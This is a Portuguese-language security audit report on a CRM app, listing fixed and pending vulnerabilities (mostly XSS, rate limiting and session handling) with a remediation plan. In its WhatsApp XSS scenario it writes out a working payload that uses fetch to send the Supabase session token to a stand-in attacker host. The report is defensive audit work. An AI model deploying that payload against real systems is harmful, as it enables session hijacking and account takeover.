# Relatório de Pendências de Segurança — CRM FVC
*Data: 30 de Março de 2026*

Este relatório detalha o progresso da auditoria iniciada em 29/03 e prioriza as correções críticas ainda pendentes no sistema.

## 1. Status Geral da Auditoria

Até o momento, uma das vulnerabilidades de severidade alta mapeadas foi corrigida e validada. O sistema ainda apresenta riscos críticos relacionados a ataques de **XSS (Cross-Site Scripting)** que podem comprometer sessões de usuários e integridade de dados.

### ✅ O que já foi sanado
- **Achado #1: Token Chatwoot exposto em arquivo de workflow.**
  - **Local:** `Workflow_Json/Chatwoot_Webhook_v1.json`
  - **Ação:** O token estático foi removido e substituído pela variável `${CHATWOOT_API_TOKEN}`, impedindo que credenciais sensíveis sejam commitadas no repositório.

---

## 2. Quadro de Pendências Priorizadas

Abaixo, as vulnerabilidades restantes organizadas pela urgência de ação e gravidade do impacto técnico:

| # | Gravidade | Vulnerabilidade | Impacto Estimado | Arquivo Alvo | Esforço |
|:--|:----------|:----------------|:-----------------|:------------|:--------|
| **2** | 🔴 **CRÍTICA** | XSS em mensagens WhatsApp | Roubo de token de sessão/localStorage. | `src/main.js:962` | 30m |
| **3** | 🟠 **ALTA** | XSS em campos do Kanban | Injeção de scripts via nomes de leads. | `src/main.js:~1295` | 20m |
| **4** | 🟠 **ALTA** | XSS via Reply do Operador | Propagação de ataques internos. | `src/main.js:~1680` | 10m |
| **5** | 🟠 **ALTA** | Sem Rate Limiting (WhatsApp) | Spam/Bloqueio da Meta API + Custos. | `src/main.js:~1640` | 45m |
| **6** | 🟡 **MÉDIA** | Falha na validação de sessão | Sessões expiradas mantêm acesso client-side. | `src/main.js:1647` | 10m |
| **9** | 🟡 **MÉDIA** | Vulnerabilidade ReDoS (npm) | Risco de DoS em tempo de build/runtime. | `package.json` | 05m |
| **7** | 🔵 **BAIXA** | Exposição de Erros do DB | Vazamento de nomes de tabelas/colunas. | `src/main.js:589...` | 15m |
| **8** | 🔵 **BAIXA** | Sem validação de Env Vars | Inicialização silenciosa de módulos falhos. | `src/supabase.js` | 05m |
| **10** | 🔵 **BAIXA** | Console logs de Produção | Poluição e vazamento de metadados. | `src/supabase.js:6` | 02m |

---

## 3. Detalhamento dos Impactos Críticos

### 🚨 Risco Imediato: XSS em Mensagens WhatsApp (Achado #2)
O uso de `innerHTML` para renderizar o conteúdo das mensagens do WhatsApp permite que qualquer pessoa de fora de sua organização envie um comando JavaScript.
- **Cenário:** O invasor envia `<img src=x onerror="fetch('https://malicioso.com/?token=' + localStorage.getItem('sb-auth-token'))">`.
- **Efeito:** Assim que o operador abrir o chat, o token do Supabase é enviado para o invasor, permitindo que ele assuma a identidade do operador.

### ⚠️ Risco Financeiro: Falta de Rate Limiting (Achado #5)
O sistema permite disparos sucessivos de mensagens sem pausa.
- **Cenário:** Um lead em loop ou um erro manual pode disparar centenas de requisições por segundo.
- **Efeito:** Bloqueio permanente da conta de desenvolvedor na Meta e cobranças inesperadas no cartão corporativo configurado no WhatsApp Cloud API.

---

## 4. Plano de Ação Recomendado

1. **Fase 1 (Imediata):** Implementar centralizadamente a função `escapeHtml` (Achados #2, #3 e #4).
2. **Fase 2 (Intermediária):** Corrigir validação de sessão e rate limits.
3. **Fase 3 (Limpeza):** Remover logs, tratar erros e atualizar dependências.

---
> [!IMPORTANT]
> A vulnerabilidade **#2** deve ser corrigida ainda hoje para evitar o risco de comprometimento de contas.
